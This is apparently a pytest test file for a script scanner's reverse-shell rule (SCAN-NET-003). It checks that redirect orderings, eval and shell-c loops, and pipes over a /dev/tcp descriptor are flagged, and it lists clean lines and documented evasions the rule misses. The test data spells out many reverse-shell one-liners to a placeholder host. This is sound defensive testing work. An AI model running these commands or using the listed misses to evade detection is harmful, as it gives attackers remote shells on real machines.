"""SCAN-NET-003 reads the redirects of a shell in any order (final review, RULES-4).

Form 1 read `<&N` straight after the shell and then `>&N`, and form 2 read `<&N` straight after the
shell and a loop that runs `do $var`. A shell whose output goes to the descriptor first, or with the
third stream in between, is the same shell (the redirects of a command are applied from left to
right and are equal here), so `sh >&3 2>&3 <&3` and `sh -i >&3 <&3` scanned `SAFE` while
`sh <&3 >&3 2>&3` was `DO_NOT_INSTALL`. The two forms now read:

- form 1: `<&N` then `>&N` (as before), or one or two `>&N` (the second may be the stream `2>&N`)
  and then `<&N`; the descriptor is the same in all of them and is not 0, 1 or 2;
- form 2 (an `exec` that opens a descriptor on a socket device, on the same line): a shell on the
  descriptor with up to two `>&N` before the `<&N`; a loop that runs what it reads with `$var`,
  `eval $var`, or a shell with `-c $var` (quotes around the variable allowed) and then a `>&N`;
  and a pipe from a descriptor into a shell whose output goes to a descriptor
  (`cat <&5 | sh >&5`).

What stays unread is named in `KNOWN_UNREAD`, which says what SECURITY.md has to say: redirects
written before the shell word, `exec` redirects of the shell that follows, the pipeline without the
`exec` on the same line, a descriptor that is a shell variable, and a form that needs two lines.

Every line is joined from parts at run time. The classes of characters and the repeats of the new
places are held by slots and counts, the way `test_rules_reverse_shell_sets.py` holds the old ones.
"""

import re
from pathlib import Path
from typing import Final

import pytest

from tests.security.char_set_helpers import (
    BLANKS,
    DIGITS,
    HOLE,
    LINE_BREAK,
    LOWER,
    NAME_CHARS,
    PRINTABLE,
    Count,
    Slot,
    difference,
    repeats_read,
    without,
)
from tests.security.reverse_shell_helpers import CONSTANT, RULE_ID, readers, scan_script
from tests.security.test_rules_reverse_shell import (
    BASH,
    HOST,
    PORT,
    SH,
    SURFACES,
    TCP,
    net_003,
    view_of,
)
from yakiire.security.models import Severity, Surface
from yakiire.security.rules import patterns

DEVICE: Final = f"{TCP}{HOST}/{PORT}"
EXEC3: Final = f"exec 3<>{DEVICE}; "
EXEC5: Final = f"exec 5<>{DEVICE}; "
LOOP: Final = f"{EXEC5}while read l <&5; "
SHELL_NAMES: Final = ("sh", "bash", "dash", "ash", "ksh", "zsh", "csh", "tcsh")
SHELL_WORD: Final = re.compile(r"(?<![\w.-])(?:ba|da|a|k|z|c|tc)?sh(?![\w-])")
FORM_DESCRIPTOR: Final = 1
FORM_EXEC: Final = 2

type Row = tuple[str, tuple[int, ...], str]  # a name, the forms that read the line, the line

# the lines of the review, then variants: the redirects of a shell in the other order
FORM_1: Final[tuple[Row, ...]] = (
    ("reviewed-output-error-input", (1,), f"{SH} >&3 2>&3 <&3"),
    ("reviewed-option-output-input", (1,), f"{SH} -i >&3 <&3"),
    ("reviewed-error-output-explicit-input", (1,), f"{BASH} 2>&3 >&3 0<&3"),
    ("reviewed-explicit-output-and-input", (1,), f"{SH} 1>&3 0<&3"),
    ("output-then-input", (1,), f"{SH} >&3 <&3"),
    ("option-output-error-input", (1,), f"{SH} -i >&3 2>&3 <&3"),
    ("error-explicit-output-explicit-input", (1,), f"{SH} 2>&3 1>&3 0<&3"),
    ("output-explicit-input-then-error", (1,), f"{SH} >&3 0<&3 2>&3"),
    ("error-input-output", (1,), f"{SH} 2>&3 <&3 >&3"),
    ("three-digits", (1,), f"{SH} >&196 <&196"),
    ("two-digits-starting-with-a-one", (1,), f"{SH} >&10 <&10"),
    ("two-digits-starting-with-a-two", (1,), f"{SH} >&20 2>&20 <&20"),
    ("a-format-of-the-script", (1,), f"{SH} >&%d 2>&%d <&%d"),
    ("a-name-of-letters", (1,), f"{SH} >&3x <&3x"),
    ("no-blank-between-the-redirects", (1,), f"{SH} >&3<&3"),
    ("no-blank-after-an-option", (1,), f"{SH} -i>&3 2>&3<&3"),
    ("tabs", (1,), f"{SH}\t>&3\t<&3"),
    ("runs-of-blanks", (1,), f"{SH}  >&3   2>&3 \t <&3"),
    ("a-path", (1,), f"/bin/{SH} -i >&3 2>&3 <&3"),
    ("long-options", (1,), f"{BASH} --norc --noprofile >&5 2>&5 <&5"),
    ("a-shell-with-exec-but-no-socket", (1,), f"exec {SH} >&3 <&3"),
    ("a-longer-script-line", (1,), f"echo go; {SH} -i >&3 2>&3 <&3; echo done"),
    *(
        (f"the-shell-{name}", (1,), f"{name} >&3 2>&3 <&3")
        for name in ("dash", "ash", "ksh", "zsh", "csh", "tcsh")
    ),
)

# form 2: the `exec` of a socket descriptor, then a shell, a loop or a pipe on it
FORM_2: Final[tuple[Row, ...]] = (
    ("reviewed-pipe-into-a-shell", (2,), f"{EXEC3}cat <&3 | /bin/{SH} >&3 2>&3"),
    ("reviewed-option-output-error-input", (1, 2), f"{EXEC3}{SH} -i >&3 2>&3 <&3"),
    ("reviewed-eval-loop", (2,), f'{LOOP}do eval "$l" >&5 2>&5; done'),
    ("reviewed-shell-loop", (2,), f'{LOOP}do {BASH} -c "$l" >&5 2>&5; done'),
    ("shell-output-then-input", (1, 2), f"{EXEC5}{SH} >&5 <&5"),
    ("shell-two-outputs-then-input", (2,), f"{EXEC5}{SH} -i >&5 >&6 <&5"),
    ("shell-error-output-input", (1, 2), f"{EXEC5}{SH} 2>&5 >&5 <&5"),
    ("eval-single-quotes", (2,), f"{LOOP}do eval '$l' >&5; done"),
    ("eval-no-quotes", (2,), f"{LOOP}do eval $l >&5; done"),
    ("eval-braces", (2,), f'{LOOP}do eval "${{l}}" >&5; done'),
    ("eval-braces-no-quotes", (2,), f"{LOOP}do eval ${{l}} >&5; done"),
    ("eval-with-tabs", (2,), f'{LOOP}do\teval\t"$l"\t>&5; done'),
    ("eval-output-by-a-number", (2,), f'{LOOP}do eval "$l" 2>&5; done'),
    ("eval-no-blank-before-the-redirect", (2,), f'{LOOP}do eval "$l">&5; done'),
    ("shell-c-no-quotes", (2,), f"{LOOP}do {SH} -c $l >&5; done"),
    ("shell-c-single-quotes", (2,), f"{LOOP}do {SH} -c '$l' >&5; done"),
    ("shell-c-a-path", (2,), f'{LOOP}do /bin/{BASH} -c "$l" >&5; done'),
    ("shell-c-tabs", (2,), f'{LOOP}do {BASH}\t-c\t"$l" >&5; done'),
    ("the-old-loop-still", (2,), f"{LOOP}do $l 2>&5 >&5; done"),
    *((f"loop-with-{name}-c", (2,), f'{LOOP}do {name} -c "$l" >&5; done') for name in SHELL_NAMES),
    ("pipe-with-options", (2,), f"{EXEC5}cat <&5 | {BASH} -i >&5 2>&5"),
    ("pipe-with-no-blanks", (2,), f"{EXEC5}cat <&5|{SH}>&5"),
    ("pipe-with-numbered-redirects", (2,), f"{EXEC5}cat 0<&5 | {SH} 1>&5"),
    ("pipe-with-tabs", (2,), f"{EXEC5}cat <&5\t|\t{SH}\t>&5"),
    ("pipe-with-a-path", (2,), f"{EXEC5}cat <&5 | /usr/bin/{SH} >&5"),
    ("pipe-with-a-udp-device", (2,), f"exec 5<>/dev/udp/{HOST}/{PORT}; cat <&5 | {SH} >&5"),
    *((f"pipe-into-{name}", (2,), f"{EXEC5}cat <&5 | {name} >&5") for name in SHELL_NAMES),
)

# the redirects that make no connection: one stream, two descriptors, the streams that every process
# has, a word that only starts like a shell, an argument that is not an option
CLEAN: Final[tuple[tuple[str, str], ...]] = (
    ("output-only", f"{SH} >&3"),
    ("input-only", f"{SH} <&3"),
    ("two-outputs", f"{SH} >&3 2>&3"),
    ("two-inputs", f"{SH} <&3 <&3"),
    ("output-then-another-descriptor", f"{SH} >&3 <&4"),
    ("output-then-the-longer-descriptor", f"{SH} >&3 <&33"),
    ("the-longer-descriptor-then-input", f"{SH} >&33 <&3"),
    ("output-then-a-name", f"{SH} >&3x <&3"),
    ("a-name-then-input", f"{SH} >&3 <&3x"),
    ("input-first-then-another-descriptor", f"{SH} <&3 >&4"),
    ("standard-output-and-input", f"{SH} >&1 <&1"),
    ("standard-error-and-input", f"{SH} >&2 <&2"),
    ("standard-input-and-output", f"{SH} >&0 <&0"),
    ("the-identity-redirects", f"{BASH} -i >&1 2>&1 <&0"),
    ("a-longer-word", f"{BASH}ful >&3 <&3"),
    ("a-dashed-word", f"{BASH}-x >&3 <&3"),
    ("a-file", f"./run.{SH} >&3 <&3"),
    ("a-script-argument", f"{SH} script >&3 <&3"),
    ("a-command-string", f"{SH} -c 'echo hi' >&3 <&3"),
    ("a-digit-is-no-option", f"{SH} -3 >&3 <&3"),
    ("a-glued-dash-is-no-option", f"{SH} -i-l >&3 <&3"),
    ("files-instead-of-descriptors", f"{SH} > out.txt < in.txt"),
    ("a-pipe-between-the-redirects", f"{SH} >&3 | cat <&3"),
    ("a-semicolon-between-the-redirects", f"{SH} >&3; cat <&3"),
    ("pipe-to-a-filter", f"{EXEC5}cat <&5 | grep x >&5"),
    ("pipe-into-a-command-string", f"{EXEC5}cat <&5 | {SH} -c 'id' >&5"),
    ("pipe-into-a-shell-with-no-output", f"{EXEC5}cat <&5 | {SH}"),
    ("pipe-from-no-descriptor", f"{EXEC5}cat | {SH} >&5"),
    ("pipe-into-a-longer-word", f"{EXEC5}cat <&5 | {BASH}ful >&5"),
    ("loop-that-echoes", f'{LOOP}do echo "$l" >&5; done'),
    ("loop-that-evals-with-no-output", f'{LOOP}do eval "$l"; done'),
    ("loop-that-runs-a-script", f'{LOOP}do {BASH} script "$l" >&5; done'),
    ("loop-that-runs-ssh", f'{LOOP}do ssh -c "$l" >&5; done'),
    ("loop-that-runs-evaluate", f'{LOOP}do evaluate "$l" >&5; done'),
    ("loop-with-another-option", f'{LOOP}do {BASH} -x "$l" >&5; done'),
    ("loop-with-a-longer-shell-name", f'{LOOP}do my{BASH} -c "$l" >&5; done'),
    ("loop-with-the-quote-glued-to-eval", f'{LOOP}do eval"$l" >&5; done'),
    ("loop-that-echoes-eval", f'{LOOP}do echo eval "$l" >&5; done'),
    ("loop-with-the-shell-glued-to-its-option", f'{LOOP}do {BASH}-c "$l" >&5; done'),
    ("loop-with-the-variable-glued-to-its-option", f"{LOOP}do {BASH} -c$l >&5; done"),
    ("loop-with-no-socket-on-the-line", 'while read l <&5; do eval "$l" >&5 2>&5; done'),
)

# what SECURITY.md says the rule does not read: a shell with its redirects before it, the redirects
# of an `exec` and the shell on the next command, the pipeline with no `exec` on the line, a
# descriptor that is a shell variable, and a form that needs two lines
KNOWN_UNREAD: Final[tuple[tuple[str, str], ...]] = (
    ("redirects-before-the-shell", f"0<&3 1>&3 2>&3 {SH}"),
    ("exec-redirects-then-a-shell", f"exec >&3 2>&3 <&3; {SH}"),
    ("a-pipeline-with-no-exec-on-the-line", f"cat <&3 | /bin/{SH} >&3 2>&3"),
    ("a-pipeline-of-two-redirects-with-no-exec", f"cat <&3 | {SH} >&3"),
    ("a-variable-for-a-descriptor", f"{SH} >&$fd <&$fd"),
)

# the same shells on two lines: no line holds one
TWO_LINES: Final[tuple[str, ...]] = (
    f"exec 3<>{DEVICE}",
    f"cat <&3 | /bin/{SH} >&3 2>&3",
)

SCRIPTS: Final[tuple[tuple[str, str], ...]] = (
    ("reviewed-pipe", FORM_2[0][2]),
    ("reviewed-output-error-input", FORM_1[0][2]),
    ("reviewed-eval-loop", FORM_2[2][2]),
    ("reviewed-shell-loop", FORM_2[3][2]),
    ("reviewed-exec-shell", FORM_2[1][2]),
)
ALL_HITS: Final = (*FORM_1, *FORM_2)


def _ids(rows: tuple[Row, ...] | tuple[tuple[str, str], ...]) -> list[str]:
    return [row[0] for row in rows]


def _severity(surface: Surface) -> Severity:
    return Severity.CRITICAL if surface == "code" else Severity.MEDIUM


# --- the forms --------------------------------------------------------------------------------


@pytest.mark.parametrize(("name", "forms", "line"), ALL_HITS, ids=_ids(ALL_HITS))
def test_a_shell_whose_redirects_come_in_the_other_order_is_read_by_its_forms(
    name: str, forms: tuple[int, ...], line: str
) -> None:
    assert readers(line) == list(forms)


@pytest.mark.parametrize(("name", "line"), CLEAN, ids=_ids(CLEAN))
def test_a_line_that_connects_no_shell_to_a_descriptor_is_read_by_no_form(
    name: str, line: str
) -> None:
    assert readers(line) == []


@pytest.mark.parametrize(("name", "line"), KNOWN_UNREAD, ids=_ids(KNOWN_UNREAD))
def test_what_the_documents_say_the_rule_does_not_read_is_no_hit(name: str, line: str) -> None:
    assert readers(line) == []


def test_a_shell_over_two_lines_is_not_read_line_by_line() -> None:
    assert all(readers(line) == [] for line in TWO_LINES)


@pytest.mark.parametrize("surface", SURFACES)
@pytest.mark.parametrize(("name", "forms", "line"), ALL_HITS, ids=_ids(ALL_HITS))
def test_each_hit_is_one_finding_at_its_first_word_critical_in_code_and_medium_elsewhere(
    name: str, forms: tuple[int, ...], line: str, surface: Surface
) -> None:
    (found,) = net_003(view_of(line, surface))
    assert (found.rule_id, found.severity) == (RULE_ID, _severity(surface))
    assert (found.line, found.col) == (1, _first_word(line) + 1)


def _first_word(line: str) -> int:
    """Where the line starts to be read: the `exec` of a socket descriptor, else the shell."""
    if "exec 3<>" in line or "exec 5<>" in line:
        return line.index("exec ")
    found = SHELL_WORD.search(line)
    assert found is not None
    return found.start()


@pytest.mark.parametrize("surface", SURFACES)
@pytest.mark.parametrize(
    ("name", "line"), [*CLEAN, *KNOWN_UNREAD], ids=_ids((*CLEAN, *KNOWN_UNREAD))
)
def test_no_surface_reads_a_clean_line_or_a_known_miss(
    name: str, line: str, surface: Surface
) -> None:
    assert net_003(view_of(line, surface)) == ()


@pytest.mark.parametrize(("name", "line"), SCRIPTS, ids=_ids(SCRIPTS))
def test_a_script_with_the_reviewed_line_is_do_not_install(
    tmp_path: Path, name: str, line: str
) -> None:
    exit_code, recommendation, rule_ids = scan_script(tmp_path, line)
    assert (exit_code, recommendation) == (1, "DO_NOT_INSTALL")
    assert RULE_ID in rule_ids


@pytest.mark.parametrize("name", ["output-only", "output-then-another-descriptor"])
def test_a_script_with_one_stream_or_two_descriptors_is_not_a_reverse_shell(
    tmp_path: Path, name: str
) -> None:
    exit_code, recommendation, rule_ids = scan_script(tmp_path, dict(CLEAN)[name])
    assert (exit_code, recommendation) == (0, "SAFE")
    assert RULE_ID not in rule_ids


# --- the classes of characters and the repeats of the new places -----------------------------


def _form_1_slots() -> tuple[Slot, ...]:
    after = without(PRINTABLE, DIGITS, LOWER) + LINE_BREAK
    return (
        Slot(1, "the descriptor, output first", f"{BASH} >&{HOLE} <&{HOLE};", "3456789%"),
        Slot(1, "after a 1, output first", f"{BASH} >&1{HOLE} <&1{HOLE};", DIGITS + LOWER),
        Slot(1, "after a 3, output first", f"{BASH} >&3{HOLE} <&3{HOLE};", DIGITS + LOWER + BLANKS),
        Slot(1, "between two outputs", f"{BASH} >&3{HOLE}2>&3 <&3", BLANKS),
        Slot(1, "between the output and the input", f"{BASH} >&3{HOLE}<&3", BLANKS),
        Slot(
            1, "a digit before the input after an output", f"{BASH} >&3 {HOLE}<&3", DIGITS + BLANKS
        ),
        Slot(1, "a digit before the first output", f"{BASH} {HOLE}>&3 <&3", DIGITS + BLANKS),
        Slot(1, "a digit before the second output", f"{BASH} >&3 {HOLE}>&3 <&3", DIGITS + BLANKS),
        Slot(1, "after the input, output first", f"{BASH} >&3 <&3{HOLE}", after),
        Slot(1, "after the second output", f"{BASH} >&3 2>&3{HOLE} <&3", BLANKS),
    )


def _form_2_slots() -> tuple[Slot, ...]:
    return (
        Slot(
            2,
            "a digit before an output of the shell",
            f"{EXEC5}{SH} {HOLE}>&5 <&5",
            DIGITS + BLANKS,
        ),
        Slot(2, "the descriptor of an output of the shell", f"{EXEC5}{SH} >&{HOLE} <&5", DIGITS),
        Slot(2, "after eval", f"{LOOP}do eval{HOLE}$l >&5; done", BLANKS),
        Slot(2, "before the variable of eval", f"{LOOP}do eval {HOLE}$l >&5; done", "\"'" + BLANKS),
        Slot(
            2,
            "after the variable of eval",
            f"{LOOP}do eval $l{HOLE} >&5; done",
            NAME_CHARS + BLANKS + "}\"'",
        ),
        Slot(2, "before the -c of a shell", f"{LOOP}do {BASH}{HOLE}-c $l >&5; done", BLANKS),
        Slot(2, "after the -c of a shell", f"{LOOP}do {BASH} -c{HOLE}$l >&5; done", BLANKS),
        Slot(2, "the option of a shell in a loop", f"{LOOP}do {BASH} -{HOLE} $l >&5; done", "c"),
        Slot(
            2,
            "before the shell of a loop",
            f"{LOOP}do {HOLE}{SH} -c $l >&5; done",
            "akzc/" + BLANKS,
        ),
        Slot(
            2,
            "before the variable of a shell in a loop",
            f"{LOOP}do {SH} -c {HOLE}$l >&5; done",
            "\"'" + BLANKS,
        ),
        Slot(
            2,
            "after the variable of a shell in a loop",
            f"{LOOP}do {SH} -c $l{HOLE} >&5; done",
            NAME_CHARS + BLANKS + "}\"'",
        ),
        Slot(2, "between the input and the pipe", f"{EXEC5}cat <&5{HOLE}| {SH} >&5", BLANKS),
        Slot(2, "after the pipe", f"{EXEC5}cat <&5 |{HOLE}{SH} >&5", "akzc/" + BLANKS),
        Slot(2, "the descriptor of the input of a pipe", f"{EXEC5}cat <&{HOLE} | {SH} >&5", DIGITS),
        Slot(
            2,
            "a digit before the output of a pipe",
            f"{EXEC5}cat <&5 | {SH} {HOLE}>&5",
            DIGITS + BLANKS,
        ),
        Slot(
            2, "the descriptor of the output of a pipe", f"{EXEC5}cat <&5 | {SH} >&{HOLE}", DIGITS
        ),
        Slot(2, "after the shell of a pipe", f"{EXEC5}cat <&5 | {SH}{HOLE}>&5", BLANKS),
    )


SLOTS: Final = (*_form_1_slots(), *_form_2_slots())

COUNTS: Final[tuple[Count, ...]] = (
    Count(1, "outputs before the input", f"{SH} {HOLE}<&3", ">&3 ", (1, 2)),
    Count(1, "digits before the input, output first", f"{SH} >&3 {HOLE}<&3", "5", (0, 1)),
    Count(1, "digits before the first output", f"{SH} {HOLE}>&3 <&3", "5", (0, 1)),
    Count(1, "digits before the second output", f"{SH} >&3 {HOLE}>&3 <&3", "5", (0, 1)),
    Count(2, "digits before the output of a shell", f"{EXEC5}{SH} {HOLE}>&5 <&5", "5", (0, 1)),
    Count(
        2,
        "digits before the output of a loop that evals",
        f"{LOOP}do eval $l {HOLE}>&5",
        "5",
        (0, 1),
    ),
    Count(2, "outputs before the input of a shell", f"{EXEC5}{SH} {HOLE}<&5", ">&5 ", (0, 1, 2)),
    Count(2, "digits before the output of a pipe", f"{EXEC5}cat <&5 | {SH} {HOLE}>&5", "5", (0, 1)),
)


@pytest.mark.parametrize("slot", SLOTS, ids=[f"{slot.form}: {slot.name}" for slot in SLOTS])
def test_a_position_reads_exactly_the_characters_listed_for_it(slot: Slot) -> None:
    pattern = patterns.compiled(CONSTANT)[slot.form]
    assert difference(pattern, slot) == ("", "")


@pytest.mark.parametrize("count", COUNTS, ids=[f"{each.form}: {each.name}" for each in COUNTS])
def test_a_repeat_is_read_for_exactly_the_numbers_of_repeats_listed(count: Count) -> None:
    assert repeats_read(patterns.compiled(CONSTANT)[count.form], count) == count.reads


def test_the_third_output_before_the_input_is_not_read() -> None:
    assert readers(f"{SH} >&3 >&3 >&3 <&3") == []
    assert readers(f"{SH} >&3 >&3 <&3") == [FORM_DESCRIPTOR]


def test_a_shell_of_each_name_is_read_with_its_outputs_first() -> None:
    for name in SHELL_NAMES:
        assert readers(f"{name} >&3 <&3") == [FORM_DESCRIPTOR], name
        assert readers(f"{EXEC5}{name} >&5 <&5") == [FORM_DESCRIPTOR, FORM_EXEC], name
